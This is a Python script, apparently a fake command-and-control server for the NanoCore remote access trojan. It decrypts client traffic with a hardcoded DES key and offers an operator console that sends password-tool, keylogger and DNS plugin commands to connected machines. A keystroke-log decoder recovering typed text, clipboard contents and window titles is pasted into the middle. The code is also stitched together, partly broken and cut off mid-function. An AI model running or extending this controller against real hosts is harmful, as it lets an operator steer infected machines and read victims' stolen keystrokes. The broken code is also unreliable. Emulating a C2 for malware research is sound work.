#!/usr/bin/env python3
# fake_c2.py
# Falso C2 para NanoCore. Escucha en 0.0.0.0:54985, descifra/deserializa
# los paquetes entrantes y permite enviar paquetes construidos o bytes crudos.
#
# Uso: python fake_c2.py [--port 54985] [--host 0.0.0.0]
#
# Consola:
#   list                          → lista clientes conectados
#   use <id>                      → selecciona cliente
#   build <cmd> <sub> [args...]   → serializa+cifra+envía un paquete
#   plugin <tipo> <sub> [guid:<uuid>] [args...]
#                                 → empaqueta como build 0 4 guid:<uuid>
#                                   pero el cuerpo es object[] de plugin:
#                                   [CommandType(byte), sub(byte), args...]
#                                   tipo: password|logging|keyboard|dns
#   password <sub> [guid:<uuid>] tool:<f1> tool:<f2> [i:<limite>]
#                                 → comando PasswordCommand.SendTools:
#                                   comprime tool1 y tool2 con LZMA alone,
#                                   los manda en object[] [0,sub,t1,t2,limite]
#                                   empaquetado como build 0 4 guid:<uuid>
#   <hex>                         → envía bytes crudos (ya cifrados) al cliente actual
#
# Args para build/plugin (cada prefijo fuerza su tag de serialización):
#   i:123  (int32, tag 7)   b:1 (byte, tag 1)   l:123 (int64, tag 8)
#   d:1.5  (double, tag 6)  f:1.5 (float, tag 11)  bool:1/0 (bool, tag 0)
#   guid:<uuid> (tag 18)    dt:<iso8601> (tag 16)   bytes:<hex> (tag 2)
#   s:<texto> (string, tag 12)   arr:s1,s2,s3 (string[], tag 17)
#
# recv_loop NO descarta nada silenciosamente: loguea header, blob cifrado,
# plain, cmd/sub/guid/nargs, args, y marca PARSE_ERROR/UNKNOWN_TAG donde falle.

import socket
import threading
import sys
import lzma
from uuid import UUID
from struct import pack, unpack
from datetime import datetime, timezone
from zlib import compress, decompress
from Crypto.Cipher import DES
from Crypto.Util.Padding import pad, unpad
from datetime import datetime, timezone

# ===== CONFIG =====
HOST = "0.0.0.0"
PORT = 54985
DES_KEY = bytes.fromhex("722018788c294897")   # key=IV
# ==================

# CommandType del plugin (GClass0.ReadPacket → switch ((CommandType)object_0[0]))
PLUGIN_CMD_NAMES = {
    "password": 0,
    "logging":  1,
    "keyboard": 2,
    "dns":      3,
}

# -------------------------
# Deserialización (tag 0..21) TOLERANTE: no lanza, marca el error
# -------------------------
def read_7bit_int(buf, idx):
    result = 0; shift = 0
    while True:
        b = buf[idx]; idx += 1
        result |= (b & 0x7F) << shift
        if (b & 0x80) == 0:
            return result, idx
        shift += 7


def u32(b): return int.from_bytes(b, 'little')


def deserialize(serial: bytes) -> list:
    list_0 = []; idx = 0; fsize = len(serial)
    while idx != fsize:
        try:
            t = serial[idx]; idx += 1
            if t == 0:
                list_0.append(serial[idx] != 0); idx += 1
            elif t == 1:
                list_0.append(serial[idx]); idx += 1
            elif t == 2:
                size = unpack('<i', serial[idx:idx+4])[0]; idx += 4
                list_0.append(serial[idx:idx+size]); idx += size
            elif t == 3:
                b0 = serial[idx]; idx += 1
                if b0 < 0x80:
                    ch = chr(b0)
                elif b0 & 0xE0 == 0xC0:
                    ch = serial[idx:idx+1].decode('utf-8'); idx += 1
                elif b0 & 0xF0 == 0xE0:
                    ch = serial[idx:idx+2].decode('utf-8'); idx += 2
                elif b0 & 0xF8 == 0xF0:
                    ch = serial[idx:idx+3].decode('utf-8'); idx += 3
                else:
                    ch = chr(b0)
                list_0.append(ch)
            elif t == 4:
                n, idx = read_7bit_int(serial, idx)
                s = serial[idx:idx+n].decode('utf-8', errors='replace'); idx += n
                list_0.append(list(s))
            elif t == 5:
                list_0.append(serial[idx:idx+16]); idx += 16
            elif t == 6:
                list_0.append(unpack('<d', serial[idx:idx+8])[0]); idx += 8
            elif t == 7:
                list_0.append(unpack('<i', serial[idx:idx+4])[0]); idx += 4
            elif t == 8:
                list_0.append(unpack('<q', serial[idx:idx+8])[0]); idx += 8
            elif t == 9:
                list_0.append(unpack('<b', serial[idx:idx+1])[0]); idx += 1
            elif t == 10:
                list_0.append(unpack('<h', serial[idx:idx+2])[0]); idx += 2
            elif t == 11:
                list_0.append(unpack('<f', serial[idx:idx+4])[0]); idx += 4
            elif t == 12:
                n, idx = read_7bit_int(serial, idx)
                list_0.append(serial[idx:idx+n].decode('utf-8', errors='replace')); idx += n
            elif t == 13:
                list_0.append(unpack('<I', serial[idx:idx+4])[0]); idx += 4
            elif t == 14:
                list_0.append(unpack('<Q', serial[idx:idx+8])[0]); idx += 8
            elif t == 15:
                list_0.append(unpack('<H', serial[idx:idx+2])[0]); idx += 2
            elif t == 16:
                raw = unpack('<q', serial[idx:idx+8])[0]; idx += 8
                ticks = raw & 0x3FFFFFFFFFFFFFFF
                kind = (raw >> 62) & 0x3
                secs = ticks // 10_000_000 - 62135596800
                frac = (ticks % 10_000_000) / 10_000_000
                dt = datetime.fromtimestamp(secs + frac, tz=timezone.utc)
                if kind != 1:
                    dt = dt.replace(tzinfo=None)
                list_0.append(dt)
            elif t == 17:
                n = u32(serial[idx:idx+4]); idx += 4
                arr = []
                for _ in range(n):
                    ln, idx = read_7bit_int(serial, idx)
                    arr.append(serial[idx:idx+ln].decode('utf-8', errors='replace'))
                    idx += ln
                list_0.append(arr)
            elif t == 18:
                if idx + 16 > fsize:
                    raise ValueError("guid truncado")
                raw = serial[idx:idx+16]; idx += 16
                b = raw[3::-1] + raw[5:3:-1] + raw[7:5:-1] + raw[8:16]
                list_0.append(UUID(bytes=b))
            elif t == 19:
                w = unpack('<i', serial[idx:idx+4])[0]; idx += 4
                h = unpack('<i', serial[idx:idx+4])[0]; idx += 4
                list_0.append((w, h))
            elif t == 20:
                x = unpack('<i', serial[idx:idx+4])[0]; idx += 4
                y = unpack('<i', serial[idx:idx+4])[0]; idx += 4
                w = unpack('<i', serial[idx:idx+4])[0]; idx += 4
                h = unpack('<i', serial[idx:idx+4])[0]; idx += 4
                list_0.append((x, y, w, h))
            elif t == 21:
                ln, idx = read_7bit_int(serial, idx)
                s = serial[idx:idx+ln].decode('utf-8', errors='replace'); idx += ln
                list_0.append(tuple(int(p) for p in s.split('.')))
            else:
                # tag desconocido: no reventar, meter resto crudo y salir
                list_0.append(("UNKNOWN_TAG", t, serial[idx:].hex()))
                idx = fsize
        except Exception as e:
            # no descartar: meter lo que queda crudo y salir
            list_0.append(("PARSE_ERROR", repr(e), serial[idx:].hex()))
            idx = fsize
    return list_0


# -------------------------
# Serialización (tag 0..21)
# -------------------------
def write_7bit_int(n: int) -> bytes:
    out = bytearray()
    while True:
        b = n & 0x7F
        n >>= 7
        if n:
            out.append(b | 0x80)
        else:
            out.append(b)
            return bytes(out)


def _guid_bytes(v: UUID) -> bytes:
    # NanoCore serializa el Guid little-endian en los 3 primeros campos
    # y big-endian en los 2 últimos (igual que su formato .NET).
    return (v.fields[0].to_bytes(4, 'little') +
            v.fields[1].to_bytes(2, 'little') +
            v.fields[2].to_bytes(2, 'little') + v.bytes[8:16])


def _dt_bytes(v: datetime) -> bytes:
    dt = v.astimezone(timezone.utc)
    ticks = int((dt.timestamp() + 62135596800) * 10_000_000)
    raw = ticks & 0x3FFFFFFFFFFFFFFF
    raw |= (1 << 62)  # DateTimeKind.Utc
    return pack('<q', raw)


def _str_bytes(s: str) -> bytes:
    b = s.encode('utf-8')
    return write_7bit_int(len(b)) + b


# -------------------------
# parse_arg: token -> bytes YA serializados con el tag correcto
# (cada prefijo fuerza su tag; no se re-infiere el tipo desde el valor)
# -------------------------
def parse_arg(tok: str) -> bytes:
    # bool (tag 0)
    if tok.startswith("bool:"):
        return bytes([0, 1 if tok[5:] not in ("0", "false", "False") else 0])
    # byte (tag 1)
    if tok.startswith("b:"):
        return bytes([1, int(tok[2:]) & 0xFF])
    # bytes[] (tag 2): <i32 len><data>
    if tok.startswith("bytes:"):
        b = bytes.fromhex(tok[6:])
    if tok.startswith("file:"):
        (tok[5:])
        return bytes([2]) + pack('<i', len(b)) + b
    # double (tag 6)
    if tok.startswith("d:"):
        return bytes([6]) + pack('<d', float(tok[2:]))
    # int32 (tag 7)
    if tok.startswith("i:"):
        return bytes([7]) + pack('<i', int(tok[2:]))
    # int64 / long (tag 8)
    if tok.startswith("l:"):
        return bytes([8]) + pack('<q', int(tok[2:]))
    # float (tag 11)
    if tok.startswith("f:"):
        return bytes([11]) + pack('<f', float(tok[2:]))
    # string (tag 12): <7bit len><utf8>
    if tok.startswith("s:"):
        return bytes([12]) + _str_bytes(tok[2:])
    # datetime (tag 16)
    if tok.startswith("dt:"):
        return bytes([16]) + _dt_bytes(datetime.fromisoformat(tok[3:]))
    # string[] (tag 17): <i32 count><7bit len><utf8>*
    if tok.startswith("arr:"):
        items = [x for x in tok[4:].split(",") if x != ""]
        out = bytes([17]) + pack('<i', len(items))
        for s in items:
            out += _str_bytes(s)
        return out
    # guid (tag 18)
    if tok.startswith("guid:"):
        return bytes([18]) + _guid_bytes(UUID(tok[5:]))
    # por defecto: string (tag 12)
    return bytes([12]) + _str_bytes(tok)


# -------------------------
# Armado de paquete
# -------------------------
def build_packet(cmd: int, subtipo: int, args: list,
                 guid: UUID = None, compress_flag: bool = False) -> bytes:
    # args es una lista de bytes ya serializados (cada uno con su tag).
    payload = bytearray()
    payload.append(1 if compress_flag else 0)
    payload.append(cmd & 0xFF)
    payload.append(subtipo & 0xFF)
    if guid:
        payload.append(1)
        payload += _guid_bytes(guid)
    else:
        payload.append(0)
    payload += b"".join(args)

    if compress_flag and len(payload) >= 860:
        body = compress(bytes(payload[1:]), level=9, wbits=-15)
        payload = bytearray([1]) + pack('<i', len(bytes(payload[1:]))) + body
    else:
        payload[0] = 0
    return bytes(payload)


def encrypt_packet(plain: bytes) -> bytes:
    cipher = DES.new(DES_KEY, DES.MODE_CBC, DES_KEY)
    return cipher.encrypt(pad(plain, DES.block_size))


def frame_packet(encrypted: bytes) -> bytes:
    return pack('<I', len(encrypted)) + encrypted


def make_packet(cmd: int, subtipo: int, args: list,
                guid: UUID = None, compress_flag: bool = False) -> bytes:
    plain = build_packet(cmd, subtipo, args, guid=guid, compress_flag=compress_flag)
    return frame_packet(encrypt_packet(plain))


def decrypt_packet(blob: bytes) -> bytes:
    cipher = DES.new(DES_KEY, DES.MODE_CBC, DES_KEY)
    plain = unpad(cipher.decrypt(blob), DES.block_size)
    if plain[0] != 0:
        size = u32(plain[1:5])
        body = plain[5:]
        for wbits in (-15, 15, 31, -9, 9):
            try:
                out = decompress(body, wbits=wbits)
                if len(out) == size:
                    return out
            except Exception:
                continue
        # no descartar: devolver plain crudo para que se vea
        print(f"    !! decompress no cuadró (size={size}, body={len(body)} B, "
              f"wbits probados)")
        return plain
    else:
        return plain[1:]

def parse_packet(plain: bytes):
    if len(plain) < 3:
        return {"comprimido": False, "cmd": None, "subtipo": None,
                "guid": None, "args": [("SHORT", plain.hex())]}
    comprimido = plain[0] != 0
    cmd_type = plain[1]
    subtipo = plain[2]
    off = 3
    guid = None
    if off + 16 <= len(plain):
        raw = plain[off:off+16]; off += 16
        b = raw[3::-1] + raw[5:3:-1] + raw[7:5:-1] + raw[8:16]
        try:
            guid = UUID(bytes=b)
        except Exception:
            guid = ("GUID_INVALID", raw.hex())
    args = deserialize(plain[off:]) if off < len(plain) else []
    return {"comprimido": comprimido, "cmd": cmd_type, "subtipo": subtipo,
            "guid": guid, "args": args}


# -------------------------
# Plugin: object[] = [CommandType(byte), sub(byte), args...]
# Se empaqueta EXACTAMENTE como build 0 4 guid:<uuid>:
#   header cmd=0, subtipo=4, guid=<uuid>
#   cuerpo = object[] serializado
# -------------------------
def build_plugin_payload(cmd_name: str, sub: int, arg_tokens: list) -> bytes:
    ct = PLUGIN_CMD_NAMES.get(cmd_name.lower())
    if ct is None:
        raise ValueError(f"CommandType desconocido: {cmd_name!r} "
                         f"(usa: {', '.join(PLUGIN_CMD_NAMES)})")

    # object_0[0] = CommandType (byte, tag 1)
    # object_0[1] = subtipo (byte, tag 1)
    pieces = [
        bytes([1, ct & 0xFF]),          # byte CommandType
        bytes([1, sub & 0xFF]),         # byte subtipo
    ]
    for tok in arg_tokens:
        pieces.append(parse_arg(tok))   # ya serializado con su tag
    return b"".join(pieces)


# -------------------------
# PasswordCommand.SendTools
#   object[] = [0, sub, tool1_lzma(byte[]), tool2_lzma(byte[]), int_0(int)]
# -------------------------
def lzma_compress(data: bytes) -> bytes:
    # LZMA "alone" (.lzma clásico): 5 bytes props + 8 bytes size + datos
    return lzma.compress(data, format=lzma.FORMAT_ALONE)


def build_password_payload(sub: int, tool1: bytes, tool2: bytes,
                           limite: int = 0) -> bytes:
    pieces = [
        bytes([1, PLUGIN_CMD_NAMES["password"]]),        # PasswordCommand = 0
        bytes([1, sub & 0xFF]),                          # SendTools = 0
        bytes([2]) + pack('<i', len(tool1)) + tool1,     # byte[] tool1
        bytes([2]) + pack('<i', len(tool2)) + tool2,     # byte[] tool2
        bytes([7]) + pack('<i', limite),                 # int_0
    ]
    return b"".join(pieces)


# -------------------------
# Servidor
# -------------------------
class Client:
    _next_id = 1
    def __init__(self, sock, addr):
        self.id = Client._next_id; Client._next_id += 1
        self.sock = sock
        self.addr = addr
        self.alive = True
        self.lock = threading.Lock()

    def send_raw(self, blob: bytes):
        with self.lock:
            self.sock.sendall(blob)

    def send_packet(self, cmd, subtipo, args, guid=None, compress_flag=False):
        blob = make_packet(cmd, subtipo, args, guid=guid, compress_flag=compress_flag)
        self.send_raw(blob)
        return blob

    def recv_loop(self):
        print(f"[C{self.id}] recv_loop iniciado")
        try:
            while self.alive:
                hdr = self._recv_exact(4)
                if not hdr:
                    print(f"[C{self.id}] EOF en header → cerrando")
                    break
                size = u32(hdr)
                if size == 0:
                    print(f"[C{self.id}] !! size=0, sigo (no cierro)")
                    continue
                if size > 10 * 1024 * 1024:
                    print(f"[C{self.id}] !! size={size} enorme, sigo (no cierro)")
                blob = self._recv_exact(size)
                if blob is None:
                    print(f"[C{self.id}] EOF en body → cerrando")
                    break
                #print(f"[C{self.id}] <<< blob cifrado ({len(blob)} B): {blob.hex()}")

                try:
                    plain = decrypt_packet(blob)
                    #print(f"[C{self.id}] <<< plain ({len(plain)} B): {plain.hex()}")
                except Exception as e:
                    print(f"[C{self.id}] !! decrypt_packet falló: {e!r} "
                          f"blob={blob.hex()}")
                    continue   # aquí sí descartamos, pero CON log

                pkt = parse_packet(plain)   # ya no devuelve None
                self._log_packet(pkt)
        except Exception as e:
            print(f"[C{self.id}] !! excepción en recv_loop: {e!r}")
        finally:
            self.alive = False
            try: self.sock.close()
            except: pass
            SERVER.clients.pop(self.id, None)
            print(f"[!] C{self.id} desconectado ({self.addr[0]}:{self.addr[1]})")

    def _recv_exact(self, n):
        buf = b""
        while len(buf) < n:
            chunk = self.sock.recv(n - len(buf))
            if not chunk:
                return None
            buf += chunk
        return buf

    def _log_packet(self, pkt):
        if pkt['cmd'] == 6 and pkt['subtipo'] == 0:
            # heartbeat
            return
        print(f"[C{self.id}] <<< cmd={pkt['cmd']} subtipo={pkt['subtipo']} "
              f"comprimido={pkt['comprimido']} guid={pkt['guid']} "
              f"nargs={len(pkt['args'])}")
        if not pkt["args"]:
            print("    (sin args)")
            return
        for i, v in enumerate(pkt['args']):
            if isinstance(v, tuple) and len(v) == 3 and v[0] in ("UNKNOWN_TAG", "PARSE_ERROR", "SHORT"):
                print(f"    [{i:02d}] {v[0]}: {v[1]!r} resto={v[2]}")
            elif isinstance(v, bytes):
                # Los bytes del LoggingCommand.ExportLogs llegan en FORMATO EXPORT
                # (salida de GClass1.method_12), no como el .dat de disco.
                # try_decode_kb_log autodetecta formato y nunca lanza.
                ok, texto = try_decode_kb_log(v)
                if ok:
                    print(f"    [{i:02d}] bytes({len(v)}) = LOG DE TECLADO:")
                    print(texto)
                else:
                    print(f"    [{i:02d}] bytes({len(v)}): {v.hex()}")
            else:
                print(f"    [{i:02d}] {type(v).__name__}: {v!r}")


class Server:
    def __init__(self, host, port):
        self.host = host
        self.port = port
        self.clients = {}
        self.current = None
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind((host, port))
        self.sock.listen(5)

    def start(self):
        print(f"[+] Falso C2 escuchando en {self.host}:{self.port}")
        print(f"[+] DES key/IV: {DES_KEY.hex()}")
        threading.Thread(target=self._accept_loop, daemon=True).start()

    def _accept_loop(self):
        while True:
            try:
                s, addr = self.sock.accept()
                c = Client(s, addr)
                self.clients[c.id] = c
                if self.current is None:
                    self.current = c.id
                print(f"\n[+] C{c.id} conectado desde {addr[0]}:{addr[1]}")
                threading.Thread(target=c.recv_loop, daemon=True).start()
            except Exception as e:
                print(f"[!] accept error: {e}")

# -----
# -*- coding: utf-8 -*-
"""
decode_kb_func.py — Decodificador de logs de teclado KB_*.dat
(Cliente NanoCore / plugin SurveillanceExClientPlugin) en formato "biblioteca".

DOS FORMATOS SOPORTADOS:

1) DISCO (KB_*.dat tal como lo escribe GClass1.method_9 con BinaryWriter):
   0x00 Time     : Int32 LE = segundos Unix (hora local escrita como si fuera UTC)
   0x01 Window   : string = prefijo de longitud LEB128 (7-bit) + UTF-8
   0x02 Clipboard: string igual que Window
   0x03 Raw      : 1 byte = código de tecla virtual (Enter 0x0D, Backspace 0x08, ...)
   0x04 Char     : 1 byte (variante binaria) o 2 bytes UTF-16LE (variante fuente)
   0x05 String   : string igual que Window

2) EXPORT (lo que el cliente envía por red: salida de GClass1.method_12,
   recibida en el C2 como byte[] del LoggingCommand.ExportLogs):
   0x00 Time     : igual que disco
   0x01/0x02     : igual que disco
   0x05 String   : RUN de caracteres colapsado -> 05 + string
                   (en la variante decompilada el tag se escribe como Int32:
                    05 00 00 00 + string; el parser tolera ambas anchuras)
   0x03 Raw run  : 03 + byte CANTIDAD (1..255) + byte TECLA
                   (idem: la variante decompilada escribe 03 00 00 00 primero)

Uso:
    texto = decode_kb_log(datos)                    # transcripción fiel
    texto = decode_kb_log(datos, limpio=True)       # con backspaces aplicados
    regs  = parse_records(datos, formato='export')  # forzar formato
    ok, texto = try_decode_kb_log(datos)            # nunca lanza (para C2)
- datos: bytes, bytearray, memoryview, ruta (str), hex (str) o lista de ints
  (acepta negativos, p. ej. sbyte[] de C#). Leer archivos SIEMPRE en binario.
- char_width: 1 o 2 (ancho del Char en formato disco); None -> autodetecta.
- formato: 'auto' | 'disco' | 'export'; en 'auto' puntúa plausibilidad
  (VKs que GClass1 puede registrar + sanidad de timestamps).
"""

from datetime import datetime, timezone

TYPES = {0: 'Time', 1: 'Window', 2: 'Clipboard', 3: 'Raw', 4: 'Char', 5: 'String'}

VK_NAMES = {
    0x08: '[BACKSPACE]', 0x09: '[TAB]', 0x0D: '[ENTER]', 0x13: '[PAUSE]',
    0x14: '[CAPSLOCK]', 0x1B: '[ESC]', 0x2C: '[PRTSC]', 0x2D: '[INSERT]',
    0x2E: '[DELETE]', 0x5B: '[LWIN]', 0x5C: '[RWIN]', 0x91: '[SCROLLLOCK]',
    0xA0: '[LSHIFT]', 0xA1: '[RSHIFT]', 0xA2: '[LCTRL]', 0xA3: '[RCTRL]',
    0xA4: '[LALT]', 0xA5: '[RALT]',
}

# Teclas que GClass1 puede registrar como Raw (keys_0 del constructor):
# F1-F24 (0x70-0x87) + Return, Back, Delete, Insert, Tab, Escape
PLAUSIBLE_VKS = ({0x08, 0x09, 0x0D, 0x1B, 0x2D, 0x2E} | set(range(0x70, 0x88)))


def _vk_name(b):
    if 0x70 <= b <= 0x87:
        return '[F%d]' % (b - 0x70 + 1)
    return VK_NAMES.get(b, '[VK_0x%02X]' % b)


def _read_varint(data, pos):
    """Prefijo de longitud 7-bit (LEB128) usado por BinaryWriter.Write(string)."""
    res, shift = 0, 0
    while True:
        if pos >= len(data):
            raise ValueError('string truncado en offset 0x%X' % pos)
        b = data[pos]
        pos += 1
        res |= (b & 0x7F) << shift
        if not (b & 0x80):
            return res, pos
        shift += 7


def _normalize_input(data):
    """Acepta bytes, bytearray, memoryview, ruta de archivo (str), hex (str),
    o lista/tupla de ints (incluidos bytes firmados negativos, p. ej. sbyte[] de C#)."""
    import os
    if isinstance(data, bytes):
        return data
    if isinstance(data, bytearray):
        return bytes(data)
    if isinstance(data, memoryview):
        return data.tobytes()
    if isinstance(data, str):
        if os.path.isfile(data):
            with open(data, 'rb') as f:
                return f.read()
        s = data.strip()
        if (len(s) >= 16 and len(s) % 2 == 0
                and all(c in '0123456789abcdefABCDEF' for c in s)):
            return bytes.fromhex(s)
        raise ValueError(
            'recibi un str (%d caracteres), pero no es una ruta existente ni una '
            'cadena hex. Si es el contenido del archivo, se leyo en modo texto y '
            'los bytes se han destruido (el modo texto elimina los 0x0D/0x0A, que '
            'en estos logs son registros Enter, y decodifica los multibyte). Lee '
            "en binario: open(ruta, 'rb').read() en Python o File.ReadAllBytes() "
            'en C#, y pasa esos bytes.' % len(s))
    if isinstance(data, (list, tuple)):
        return bytes(int(b) & 0xFF for b in data)
    raise ValueError('tipo de entrada no soportado (%s): pasa bytes, bytearray, '
                     'memoryview, ruta de archivo, cadena hex o lista de ints'
                     % type(data).__name__)


def _parse(data, char_w, export):
    """Parser comun. export=False -> formato disco; export=True -> formato export
    (runs con cantidad y tolerancia a tags escritos como Int32)."""
    recs, pos, n = [], 0, len(data)
    while pos < n:
        off = pos
        t = data[pos]
        pos += 1
        if t not in TYPES:
            raise ValueError('tipo de registro desconocido 0x%02X en offset 0x%X' % (t, off))
        if t == 0:  # Time: Int32 LE
            if pos + 4 > n:
                raise ValueError('Time truncado en offset 0x%X' % off)
            val = int.from_bytes(data[pos:pos + 4], 'little', signed=True)
            pos += 4
            recs.append({'off': off, 'type': 'Time', 'unix': val})
        elif t in (1, 2):  # Window / Clipboard: string
            ln, pos = _read_varint(data, pos)
            if pos + ln > n:
                raise ValueError('string truncado en offset 0x%X' % off)
            recs.append({'off': off, 'type': TYPES[t],
                         'text': data[pos:pos + ln].decode('utf-8', 'replace')})
            pos += ln
        elif t == 5:  # String (run de Char colapsado en export; String en disco)
            if export and pos + 3 <= n and data[pos:pos + 3] == b'\x00\x00\x00':
                pos += 3  # tag escrito como Int32 (Write(5) de la variante decompilada)
            ln, pos = _read_varint(data, pos)
            if pos + ln > n:
                raise ValueError('string truncado en offset 0x%X' % off)
            recs.append({'off': off, 'type': 'String',
                         'text': data[pos:pos + ln].decode('utf-8', 'replace')})
            pos += ln
        elif t == 3:  # Raw
            if export:
                if pos + 3 <= n and data[pos:pos + 3] == b'\x00\x00\x00':
                    pos += 3  # tag Int32 (Write(3))
                if pos + 2 > n:
                    raise ValueError('Raw run truncado en offset 0x%X' % off)
                cnt = data[pos]
                key = data[pos + 1]
                pos += 2
                if cnt < 1:
                    raise ValueError('cantidad de run invalida (%d) en offset 0x%X' % (cnt, off))
                recs.append({'off': off, 'type': 'Raw', 'vk': key, 'count': cnt})
            else:
                if pos >= n:
                    raise ValueError('Raw truncado en offset 0x%X' % off)
                recs.append({'off': off, 'type': 'Raw', 'vk': data[pos], 'count': 1})
                pos += 1
        else:  # 4 Char (solo formato disco)
            if pos + char_w > n:
                raise ValueError('Char truncado en offset 0x%X' % off)
            raw = data[pos:pos + char_w]
            pos += char_w
            recs.append({'off': off, 'type': 'Char',
                         'char': raw.decode('cp1252') if char_w == 1 else raw.decode('utf-16-le')})
    return recs


def _score(recs):
    """Plausibilidad de un parseo: [raw_ratio, time_ratio]. 1.0 = todo creible."""
    raw_n = raw_ok = 0
    for r in recs:
        if r['type'] == 'Raw':
            c = r.get('count', 1)
            raw_n += c
            if r['vk'] in PLAUSIBLE_VKS:
                raw_ok += c
    t_n = t_ok = 0
    for r in recs:
        if r['type'] == 'Time':
            t_n += 1
            if 946684800 <= r['unix'] <= 2145916800:  # 2000..2038
                t_ok += 1
    return [raw_ok / raw_n if raw_n else 1.0,
            t_ok / t_n if t_n else 1.0]


def parse_records(data, char_width=None, formato='auto'):
    """Decodifica y devuelve la lista de registros como dicts:
    {'off','type','unix'|'vk'|'char'|'text','count'}.
    formato: 'auto' | 'disco' | 'export'."""
    data = _normalize_input(data)
    if formato in ('disco', 'disk', 'raw'):
        return _parse(data, char_width if char_width in (1, 2) else _auto_width(data), False)
    if formato in ('export', 'red', 'network'):
        return _parse(data, char_width if char_width in (1, 2) else 1, True)
    # auto: probar ambos formatos (y anchos de Char) y elegir el mas plausible
    best, best_score = None, None
    for exp in (False, True):
        for w in (1, 2):
            try:
                recs = _parse(data, w, exp)
            except ValueError:
                continue
            sc = _score(recs)
            if best is None or sc > best_score:
                best, best_score = recs, sc
    if best is None:
        raise ValueError('los datos (%d bytes) no son un log KB_*.dat valido '
                         'ni en formato disco ni export (fallo con ancho de '
                         'Char 1 y 2)' % len(data))
    return best


def _auto_width(data):
    for w in (1, 2):
        try:
            _parse(data, w, False)
            return w
        except ValueError:
            continue
    return 1


def _iso(unix):
    try:
        return datetime.fromtimestamp(unix, tz=timezone.utc).strftime('%Y-%m-%d %H:%M:%S')
    except Exception:
        return 'unix=%d (fuera de rango)' % unix


def render_transcript(recs):
    """Transcripción fiel: marcadores [ENTER], [BACKSPACE], cabeceras de tiempo y ventana.
    Los runs del formato export se muestran compactos: [BACKSPACE x 8]."""
    lines, buf = [], []

    def flush():
        if buf:
            lines.append(''.join(buf))
            buf.clear()

    for r in recs:
        t = r['type']
        if t == 'Time':
            flush()
            lines.append('[%s UTC]' % _iso(r['unix']))
        elif t == 'Window':
            flush()
            lines.append('=== %s ===' % r['text'])
        elif t == 'Clipboard':
            flush()
            lines.append('[PORTAPAPELES] %s' % r['text'])
        elif t in ('Char', 'String'):
            buf.append(r['char'] if t == 'Char' else r['text'])
        elif t == 'Raw':
            name = _vk_name(r['vk'])
            cnt = r.get('count', 1)
            if name == '[ENTER]':
                buf.append('[ENTER x %d]' % cnt if cnt > 1 else '[ENTER]')
                flush()
            elif cnt > 1:
                buf.append('%s x %d' % (name, cnt))
            else:
                buf.append(name)
    flush()
    return '\n'.join(lines)


def render_clean(recs):
    """Texto tal cual quedó escrito: aplica los backspaces y omite teclas especiales.
    El búfer es un str plano para que los backspaces borren UN carácter,
    tanto si viene de registros Char (disco) como de String (export)."""
    lines = []
    text = ''

    def flush():
        nonlocal text
        if text:
            lines.append(text)
            text = ''

    for r in recs:
        t = r['type']
        if t == 'Time':
            flush()
            lines.append('')
            lines.append('[%s UTC]' % _iso(r['unix']))
        elif t == 'Window':
            flush()
            lines.append('=== %s ===' % r['text'])
        elif t == 'Clipboard':
            flush()
            lines.append('[PORTAPAPELES] %s' % r['text'])
        elif t == 'Char':
            text += r['char']
        elif t == 'String':
            text += r['text']
        elif t == 'Raw':
            name = _vk_name(r['vk'])
            cnt = r.get('count', 1)
            if name == '[ENTER]':
                flush()
                lines.extend([''] * cnt)
            elif name == '[BACKSPACE]':
                text = text[:-cnt]
            elif name == '[TAB]':
                text += '\t' * cnt
    flush()
    return '\n'.join(lines)


def decode_kb_log(data, char_width=None, limpio=False, formato='auto'):
    """Función principal: array de bytes (+ ancho de Char, + formato) -> texto desofuscado.
    limpio=False -> transcripción fiel con marcadores; limpio=True -> backspaces aplicados."""
    recs = parse_records(data, char_width=char_width, formato=formato)
    return render_clean(recs) if limpio else render_transcript(recs)


def try_decode_kb_log(data, **kw):
    """Versión segura para incrustar (p. ej. en el loop de un C2): nunca lanza.
    Devuelve (True, texto) si los bytes son un log de teclado decodificable,
    o (False, motivo) si no lo son (otro tipo de bytes, datos corruptos...)."""
    try:
        return True, decode_kb_log(data, **kw)
    except Exception as e:
        return False, repr(e)

# -----

def main():
    global SERVER
    host, port = HOST, PORT
    if "--port" in sys.argv:
        port = int(sys.argv[sys.argv.index("--port")+1])
    if "--host" in sys.argv:
        host = sys.argv[sys.argv.index("--host")+1]

    SERVER = Server(host, port)
    SERVER.start()

    print("\nComandos: list | use <id> | build <cmd> <sub> [args...] | "
          "plugin <tipo> <sub> [guid:<uuid>] [args...] | "
          "password <sub> [guid:<uuid>] tool:<f1> tool:<f2> [i:<limite>] | "
          "<hex> (crudo)")
    try:
        while True:
            line = input("c2> ").strip()
            if not line:
                continue
            parts = line.split()
            cmd = parts[0].lower()

            if cmd == "list":
                if not SERVER.clients:
                    print("(sin clientes)")
                for cid, c in SERVER.clients.items():
                    mark = "*" if cid == SERVER.current else " "
                    print(f" {mark} C{cid} {c.addr[0]}:{c.addr[1]} alive={c.alive}")
                continue

            if cmd == "use":
                if len(parts) < 2:
                    print("Uso: use <id>")
                    continue
                cid = int(parts[1])
                if cid in SERVER.clients:
                    SERVER.current = cid
                    print(f"[+] Cliente actual: C{cid}")
                else:
                    print(f"[!] No existe C{cid}")
                continue

            if cmd == "build":
                if SERVER.current is None or SERVER.current not in SERVER.clients:
                    print("[!] No hay cliente seleccionado (use <id>)")
                    continue
                if len(parts) < 3:
                    print("Uso: build <cmd> <subtipo> [args...]")
                    continue
                c = SERVER.clients[SERVER.current]
                try:
                    cmd_t = int(parts[1])
                    sub = int(parts[2])

                    pkt_guid = None
                    raw_args = []
                    for t in parts[3:]:
                        if t.startswith("guid:"):
                            pkt_guid = UUID(t[5:])   # GUID del header, NO arg
                        else:
                            raw_args.append(t)

                    args = [parse_arg(t) for t in raw_args]
                    blob = c.send_packet(cmd_t, sub, args, guid=pkt_guid)
                    print(f"[+] Enviado cmd={cmd_t} sub={sub} guid={pkt_guid} "
                          f"args_wire={[a.hex() for a in args]} ({len(blob)} B)")
                except Exception as e:
                    print(f"[!] Error: {e}")
                continue

            if cmd == "plugin":
                if SERVER.current is None or SERVER.current not in SERVER.clients:
                    print("[!] No hay cliente seleccionado (use <id>)")
                    continue
                if len(parts) < 3:
                    print("Uso: plugin <password|logging|keyboard|dns> <subtipo> "
                          "[guid:<uuid>] [args...]")
                    continue
                c = SERVER.clients[SERVER.current]
                try:
                    cmd_name = parts[1]
